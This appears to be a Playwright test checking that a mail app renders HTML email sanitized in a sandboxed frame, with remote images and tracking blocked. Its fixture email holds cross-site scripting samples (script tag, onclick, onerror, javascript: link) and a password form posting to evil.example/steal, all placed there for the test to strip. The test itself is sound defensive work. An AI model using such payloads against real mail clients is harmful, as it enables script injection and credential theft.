import { admin, blockExternalRequests, connectLocalBridgeMailAccount, expect, post, test } from './instance';

test.use({ preSeedAdmin: true });

// A 3x2 PNG, so the test can tell the inline logo really loaded.
const logoPNG =
  'iVBORw0KGgoAAAANSUhEUgAAAAMAAAACCAYAAACddGYaAAAAEUlEQVR4nGPgqrD5D8MMyBwAf8cKbzF43gsAAAAASUVORK5CYII=';

function newsletter(): string {
  return [
    'From: Samira Chen <samira@studio.example>',
    'To: alice@example.test',
    'Subject: Trail newsletter',
    'Date: Mon, 30 Nov 2026 12:00:00 +0000',
    'Message-ID: <trail-newsletter@studio.example>',
    'MIME-Version: 1.0',
    'Content-Type: multipart/related; boundary="rel"',
    '',
    '--rel',
    'Content-Type: multipart/alternative; boundary="alt"',
    '',
    '--alt',
    'Content-Type: text/plain; charset=utf-8',
    '',
    'Plain trail newsletter.',
    '--alt',
    'Content-Type: text/html; charset=utf-8',
    '',
    '<html><head><style>h1{color:rgb(10, 120, 60)}</style></head><body>' +
      '<h1>Trail news</h1>' +
      '<p id="greeting" onclick="parent.document.title=\'clicked\'">Hello from the ridge.</p>' +
      "<script>parent.document.title='pwned'</script>" +
      '<img src="x" onerror="parent.document.title=\'onerror\'">' +
      '<img src="cid:logo@studio.example" alt="Studio logo">' +
      '<img src="https://tracker.example/pixel.gif" alt="">' +
      '<a href="https://example.com/trail">Read the full story</a>' +
      '<a href="javascript:parent.document.title=\'link\'">Bad link</a>' +
      '<form action="https://evil.example/steal"><input name="password"></form>' +
      '</body></html>',
    '--alt--',
    '--rel',
    'Content-Type: image/png',
    'Content-ID: <logo@studio.example>',
    'Content-Disposition: inline; filename="logo.png"',
    'Content-Transfer-Encoding: base64',
    '',
    logoPNG,
    '--rel--',
    '',
  ].join('\r\n');
}

// Each script in the message would set the app's title to one of these.
const scriptTitles = /pwned|clicked|onerror|link/;

test('shows HTML mail sanitized in a sandboxed frame with inline images and remote content blocked', async ({
  page,
  context,
  origin,
  fakeMail,
}) => {
  await post(context, origin, '/auth/setup', admin);
  await fakeMail.deliverMessage({ subject: 'Trail newsletter', body: '', raw: newsletter() });
  const account = await connectLocalBridgeMailAccount(context, origin, fakeMail, { name: 'Personal' });

  const remoteRequests = await blockExternalRequests(context, origin);

  // Sync now and wait for the message to be stored, so the list loads with it.
  await post(context, origin, `/mail/accounts/${account.id}/sync`);
  await expect
    .poll(async () => {
      const response = await context.request.get(origin + '/api/v1/mail/messages');
      const page = (await response.json()) as { items?: { subject: string }[] };
      return (page.items ?? []).map((message) => message.subject);
    })
    .toContain('Trail newsletter');

  await page.goto('/mail');
  const readingPane = page.getByTestId('mail-reading-pane');
  await page.getByTestId('mail-list-pane').getByRole('button', { name: /Trail newsletter/ }).click();

  const frameElement = readingPane.getByTestId('mail-html-frame');
  await expect(frameElement).toBeVisible();
  await expect(frameElement).toHaveAttribute('sandbox', 'allow-popups allow-popups-to-escape-sandbox');
  await expect(frameElement).toHaveAttribute('referrerpolicy', 'no-referrer');
  await expect(readingPane.getByTestId('mail-remote-blocked')).toContainText('Remote images in this message are blocked');

  const frame = page.frameLocator('[data-testid=mail-html-frame]');
  await expect(frame.getByRole('heading', { name: 'Trail news' })).toHaveCSS('color', 'rgb(10, 120, 60)');
  await expect(frame.locator('#greeting')).toHaveText('Hello from the ridge.');

  // Nothing that could run script survives, and clicking does nothing.
  await expect(frame.locator('script, form, input, [onclick], [onerror]')).toHaveCount(0);
  await frame.locator('#greeting').click();
  await expect(page).not.toHaveTitle(scriptTitles);

  // The cid: logo arrives as a data: URL and really decodes.
  const logo = frame.getByRole('img', { name: 'Studio logo' });
  await expect(logo).toHaveAttribute('src', /^data:image\/png;base64,/);
  await expect.poll(() => logo.evaluate((img: HTMLImageElement) => img.naturalWidth)).toBe(3);

  // The tracking pixel's URL never reaches the document.
  await expect(frame.locator('img[src*="tracker.example"]')).toHaveCount(0);

  // Links open in a new tab with no referrer; javascript: links lose their href.
  const link = frame.getByRole('link', { name: 'Read the full story' });
  await expect(link).toHaveAttribute('href', 'https://example.com/trail');
  await expect(link).toHaveAttribute('target', '_blank');
  await expect(link).toHaveAttribute('rel', 'noopener noreferrer');
  await expect(frame.getByText('Bad link')).toBeVisible();
  await expect(frame.locator('a[href^="javascript"]')).toHaveCount(0);

  await expect(page).not.toHaveTitle(scriptTitles);
  expect(remoteRequests).toEqual([]);
});
